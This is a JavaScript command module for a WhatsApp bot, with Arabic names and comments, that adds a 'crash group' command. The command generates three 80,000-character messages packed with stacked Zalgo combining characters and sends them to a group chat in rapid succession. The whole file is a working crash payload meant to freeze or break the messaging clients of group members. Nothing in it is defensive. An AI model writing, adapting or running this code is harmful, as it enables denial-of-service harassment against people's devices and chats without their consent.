/**
 * @file src/commands/crash_group.js
 * @description أمر .كراش_كروب / .كراش_مجموعة / .كراش_جروب لإرسال 3 رسائل Zalgo بحجم 80 ألف حرف ثم التوقف
 */

const CONFIG = Object.freeze({
    BOT_NAME: '❄️ 𝑨𝑳𝑽𝑨𝑹𝑰𝑨 𝑩𝑶𝑻 ❄️',
    MESSAGES_COUNT: 3,
    MESSAGE_DELAY_MS: 800,
    TARGET_CHARS_PER_MESSAGE: 80000,
    ZALGO_UP: ['\u0300', '\u0301', '\u0302', '\u0303', '\u0304', '\u0305', '\u0306', '\u0307', '\u0308', '\u030a', '\u030b', '\u030c', '\u030d', '\u030e', '\u0310', '\u0311'],
    ZALGO_DOWN: ['\u0316', '\u0317', '\u0318', '\u0319', '\u031c', '\u031d', '\u031e', '\u031f', '\u0320', '\u0323', '\u0324', '\u0325', '\u0326', '\u0327', '\u0328', '\u0329'],
    ZALGO_MID: ['\u0334', '\u0335', '\u0336', '\u0337', '\u0338', '\u0339', '\u033a', '\u033b', '\u033c', '\u033d', '\u033e']
});

const FOOTER = `*❃⋅━̊━̊━̊---━̊━̊━̊━̊❄️━̊━̊━̊━̊━̊━̊━̊⋅❃*\n\`❄️ 𝑨𝒍𝒗𝒂𝒓𝒊𝒂\``;

const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

function distortText(text, intensity = 16) {
    let out = '';
    for (let i = 0; i < text.length; i++) {
        const ch = text[i];
        out += ch;
        if (/\s/.test(ch)) continue;
        for (let u = 0; u < intensity; u++) {
            out += CONFIG.ZALGO_UP[(i * 7 + u * 3) % CONFIG.ZALGO_UP.length];
        }
        for (let m = 0; m < Math.max(3, Math.floor(intensity / 2)); m++) {
            out += CONFIG.ZALGO_MID[(i * 5 + m * 2) % CONFIG.ZALGO_MID.length];
        }
        for (let d = 0; d < intensity; d++) {
            out += CONFIG.ZALGO_DOWN[(i * 11 + d * 3) % CONFIG.ZALGO_DOWN.length];
        }
    }
    return out;
}

function buildCrashPayload(msgIndex) {
    const header = distortText(`❄️ 𝑨𝑳𝑽𝑨𝑹𝑰𝑨 [${msgIndex}/${CONFIG.MESSAGES_COUNT}] ❄️`, 14);
    const seedLine = distortText(`◈ ${CONFIG.BOT_NAME} #${msgIndex} ◈`, 16) + '\n';
    const targetBodyLength = Math.max(
        seedLine.length,
        CONFIG.TARGET_CHARS_PER_MESSAGE - header.length - FOOTER.length - 10
    );
    const repeatCount = Math.ceil(targetBodyLength / seedLine.length);
    const body = seedLine.repeat(repeatCount).slice(0, targetBodyLength);

    return `${header}\n\n${body}\n\n${FOOTER}`;
}

export async function crashGroupCommand(ctx) {
    const { sock, message, jid, reply } = ctx;
    const chatId = jid || message?.key?.remoteJid;
    if (!chatId) return;

    try {
        if (sock?.sendMessage && message?.key) {
            await sock.sendMessage(chatId, { react: { text: '⚡', key: message.key } }).catch(() => {});
        }

        for (let i = 1; i <= CONFIG.MESSAGES_COUNT; i++) {
            const payload = buildCrashPayload(i);
            if (typeof reply === 'function') {
                await reply(payload);
            } else if (sock?.sendMessage) {
                await sock.sendMessage(chatId, { text: payload }, message?.key ? { quoted: message } : {});
            }

            if (i < CONFIG.MESSAGES_COUNT) {
                await sleep(CONFIG.MESSAGE_DELAY_MS);
            }
        }
    } catch (err) {
        console.error('[كراش_كروب] خطأ:', err);
    }
}

export default {
    name: 'كراش_كروب',
    command: ['كراش_كروب', 'كراش_مجموعة', 'كراش_جروب'],
    category: 'group',
    description: 'إرسال 3 رسائل Zalgo بحجم 80 ألف حرف ثم التوقف',
    handler: crashGroupCommand
};
